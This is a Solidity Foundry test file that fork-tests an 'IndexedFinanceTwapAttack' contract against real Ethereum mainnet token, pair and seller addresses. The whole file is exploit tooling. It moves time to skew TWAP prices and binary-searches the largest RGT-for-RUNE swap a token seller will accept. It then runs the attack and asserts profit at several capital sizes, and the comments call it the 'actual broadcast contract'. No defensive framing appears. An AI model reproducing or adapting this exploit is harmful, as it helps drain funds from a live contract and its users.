// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/Interfaces.sol";
import "../src/FakeToken.sol";
import "../src/IndexedFinanceTwapAttack.sol";

/// @title End-to-end fork tests of the actual broadcast contract
/// @notice Pinned at Ethereum block 26682333 (2026-12-22 00:24:59 UTC).
contract IndexedTwapAttackContractTest is Test {
    address constant RUNE = 0x3155BA85D5F96b2d030a4966AF206230e46849cb;
    address constant RGT  = 0xD291E7a03283640FDc51b121aC401383A46cC623;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant SELLER = 0xBe54f877a0B4B85c01456af1ec95426C70925334;

    receive() external payable {}

    function _wethRes(address pair) internal view returns (uint256) {
        address t0 = IUniswapV2Pair(pair).token0();
        (uint112 r0, uint112 r1, ) = IUniswapV2Pair(pair).getReserves();
        return t0 == WETH ? uint256(r0) : uint256(r1);
    }

    function _run(uint256 wuni) internal returns (uint256 total, uint256 profit, uint256 dRgt) {
        uint256 snap = vm.snapshotState();
        vm.deal(address(this), 100 ether);
        uint256 ethBefore = address(this).balance;
        address uniPair = IUniswapV2Factory(0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f).getPair(RGT, WETH);
        uint256 uniWeth = _wethRes(uniPair);
        uint256 sushiWeth = _wethRes(0x18A797C7C70c1Bf22fDee1c09062aBA709caCf04);
        uint256 wSushi = wuni * sushiWeth / uniWeth;
        total = wuni + wSushi + 1e12;

        uint256 t0 = ((block.timestamp / 3600) + 1) * 3600;
        vm.warp(t0);
        IndexedFinanceTwapAttack attack = new IndexedFinanceTwapAttack{value: total}(wuni);

        vm.warp(t0 + 1300);
        vm.roll(block.number + 120);

        uint256 sellerBal = IERC20(RUNE).balanceOf(SELLER);
        uint256 rgtBal = IERC20(RGT).balanceOf(address(attack));
        uint256 hi = rgtBal * 10000 / 10500;
        uint256 lo = 0;
        for (uint256 i = 0; i < 60; i++) {
            uint256 mid = (lo + hi + 1) / 2;
            try IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, mid) returns (uint256 m) {
                if (m <= sellerBal - 1) lo = mid; else hi = mid - 1;
            } catch { hi = mid - 1; }
        }
        dRgt = lo;
        if (lo > 0) {
            attack.execute(lo);
            uint256 afterBal = address(this).balance;
            if (afterBal > ethBefore) profit = afterBal - ethBefore;
        }
        emit log_named_uint("wUni", wuni);
        emit log_named_uint("  totalCapitalWei", total);
        emit log_named_uint("  dRgt", dRgt);
        emit log_named_uint("  profitWei", profit);
        emit log_named_uint("  sellerRuneAfter", IERC20(RUNE).balanceOf(SELLER));
        vm.revertToState(snap);
    }

    function test_attackContract_endToEnd_recommended() public {
        (uint256 total, uint256 profit, uint256 d) = _run(0.011 ether);
        assertGt(d, 0, "D=0");
        assertGt(profit, 0, "not profitable");
        emit log_named_uint("recommended capitalWei", total);
    }

    function test_attackContract_minCapital() public {
        (uint256 total, uint256 profit, ) = _run(0.004 ether);
        emit log_named_uint("min capital totalWei", total);
        emit log_named_uint("min capital profitWei", profit);
        assertGt(profit, 0, "min size must be profitable");
    }

    function test_attackContract_maxProfitSize() public {
        (uint256 total, uint256 profit, ) = _run(1.0 ether);
        emit log_named_uint("max size capitalWei", total);
        emit log_named_uint("max size profitWei", profit);
        assertGt(profit, 0, "max size must be profitable");
    }

    function test_attackContract_size2() public {
        (uint256 total, uint256 profit, ) = _run(2.0 ether);
        emit log_named_uint("size2 capitalWei", total);
        emit log_named_uint("size2 profitWei", profit);
        assertGt(profit, 0, "size2 must be profitable");
    }
}
